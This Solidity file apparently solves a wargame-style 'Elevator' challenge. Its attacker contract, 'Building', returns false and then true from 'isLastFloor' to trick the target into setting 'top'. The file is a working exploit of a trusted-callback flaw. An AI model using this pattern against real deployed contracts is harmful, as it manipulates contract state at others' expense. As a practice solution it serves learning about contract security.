// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

contract Building {
    Elevator public el = Elevator(0xAc89A2083aAcBb2A48af8c7b475515Cd9F5db386);
    bool public switchFlipped = false;

    function hack() public {
        el.goTo(1);
    }

    function isLastFloor(uint) external returns (bool) {
        if (! switchFlipped) {
            switchFlipped = true;
            return false;
        } else {
            switchFlipped = false;
            return true;
        }
    }
}

contract Elevator {
  bool public top;
  uint public floor;

  function goTo(uint _floor) public {
    Building building = Building(msg.sender);

    if (! building.isLastFloor(_floor)) {
      floor = _floor;
      top = building.isLastFloor(floor);
    }
  }
}
